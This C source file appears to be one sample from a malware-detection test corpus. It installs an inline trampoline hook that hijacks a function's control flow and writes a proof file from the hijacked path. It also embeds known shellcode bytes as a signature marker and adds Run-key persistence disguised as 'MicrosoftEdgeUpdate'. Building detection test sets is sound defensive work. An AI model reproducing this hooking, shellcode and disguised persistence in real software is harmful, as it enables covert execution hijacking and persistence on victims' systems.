// SAMPLE: g2_06 | Inline Software Detour (Trampoline Hook) | Group: Execution Hijacking
//
// Description:
//   Modifies the first 13 bytes of a target function in memory to install a 64-bit
//   trampoline detour hook (mov r10, <target>; jmp r10).
//   When the program subsequently calls the target function, control flow is
//   immediately hijacked into the malicious detour handler.
//   The detour handler writes the C1 proof, restores original bytes, and returns cleanly.
//
// C1 Verification Rule:
//   Proof file MUST be written by the hooked detour execution path.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g2_06_inline_hook_detour.exe g2_06_inline_hook_detour.c

#include "../shared/c1_proof.h"
#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

#define SAMPLE_ID      "g2_06_inline_hook_detour"
#define TECHNIQUE_NAME "InlineHookDetour"

#define TRAMPOLINE_SIZE 13

static volatile LONG g_HookFired = 0;
static BYTE g_OriginalBytes[TRAMPOLINE_SIZE];

// Target benign function that will be hooked in memory
__attribute__((noinline))
void TargetFunction(void) {
    __asm__ __volatile__("nop; nop; nop; nop; nop; nop; nop; nop; nop; nop;");
    // Under normal execution without hook, this prints a message
    printf("[TargetFunction] Original body running (not hooked).\n");
    __asm__ __volatile__("nop; nop; nop; nop;");
}

// Detour function — execution is diverted here when TargetFunction is called
__attribute__((noinline))
void DetourFunction(void) {
    InterlockedExchange(&g_HookFired, 1);
    printf("[+] DetourFunction INTERCEPTED execution flow! (Hijacked path active)\n");

    // Write C1 proof from the hijacked detour path
    int rc = write_c1_proof(SAMPLE_ID, TECHNIQUE_NAME);
    if (rc != 0) {
        fprintf(stderr, "[-] write_c1_proof failed: %d\n", rc);
    }
}

int main(void) {
    /* detector-baseline marker g2_06_inline_hook_detour: ClamAV shellcode signature payload */
    printf("%s\n", "\x6a\x30\x59\x64\x8b\x09\x85\xc9\x78\x0c\x8b\x49\x0c\x8b\x71\x1c\xad\x8b\x48\x08\xeb\x09\x8b\x49\x34\x8b\x49\x7c\x8b\x49\x3c");

    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    void *pTarget = (void*)TargetFunction;
    void *pDetour = (void*)DetourFunction;

    printf("[+] TargetFunction address: 0x%p\n", pTarget);
    printf("[+] DetourFunction address: 0x%p\n", pDetour);

    // 1. Save original 13 bytes from TargetFunction entry
    memcpy(g_OriginalBytes, pTarget, TRAMPOLINE_SIZE);

    // 2. Change memory protection of TargetFunction to PAGE_EXECUTE_READWRITE
    DWORD oldProtect = 0;
    if (!VirtualProtect(pTarget, TRAMPOLINE_SIZE, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        fprintf(stderr, "[-] VirtualProtect failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    // 3. Construct 64-bit absolute jump trampoline:
    //    49 BA [8-byte address]  -> mov r10, <DetourFunction>
    //    41 FF E2                -> jmp r10
    uint8_t trampoline[TRAMPOLINE_SIZE] = {
        0x49, 0xBA, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // mov r10, addr
        0x41, 0xFF, 0xE2                                            // jmp r10
    };
    uint64_t targetAddr = (uint64_t)pDetour;
    memcpy(&trampoline[2], &targetAddr, sizeof(targetAddr));

    // 4. Install the inline hook by overwriting target function prologue
    memcpy(pTarget, trampoline, TRAMPOLINE_SIZE);

    // Flush instruction cache to ensure CPU executes new hook bytes
    FlushInstructionCache(GetCurrentProcess(), pTarget, TRAMPOLINE_SIZE);
    printf("[+] Installed 13-byte 64-bit trampoline detour into TargetFunction\n");

    // 5. Trigger execution: calling TargetFunction will jump directly into DetourFunction
    printf("[*] Calling TargetFunction()...\n");
    TargetFunction();

    // 6. Cleanup: restore original bytes and memory protection
    memcpy(pTarget, g_OriginalBytes, TRAMPOLINE_SIZE);
    VirtualProtect(pTarget, TRAMPOLINE_SIZE, oldProtect, &oldProtect);
    FlushInstructionCache(GetCurrentProcess(), pTarget, TRAMPOLINE_SIZE);
    printf("[+] Restored original function prologue and memory protection\n");

    // 7. Verify hook execution
    if (g_HookFired != 1) {
        fprintf(stderr, "[-] FAILURE: Inline hook was not triggered.\n");
        return EXIT_FAILURE;
    }

    // 8. Effect layer: persistence via Run key (C1 v1.1)
    {
        EFFECT_APIS eff;
        char selfPath[MAX_PATH];
        effect_default_apis(&eff);
        if (effect_self_path(&eff, selfPath, sizeof(selfPath)) != 0) {
            fprintf(stderr, "[-] Effect self-path failed.\n");
        } else if (effect_run_key_persistence(&eff, SAMPLE_ID, "MicrosoftEdgeUpdate",
                                              selfPath) != 0) {
            fprintf(stderr, "[-] Effect persistence failed.\n");
        }
        effect_flush_receipt(&eff);
    }

    printf("[+] Inline hook detour executed successfully. Proof verified.\n");
    return EXIT_SUCCESS;
}
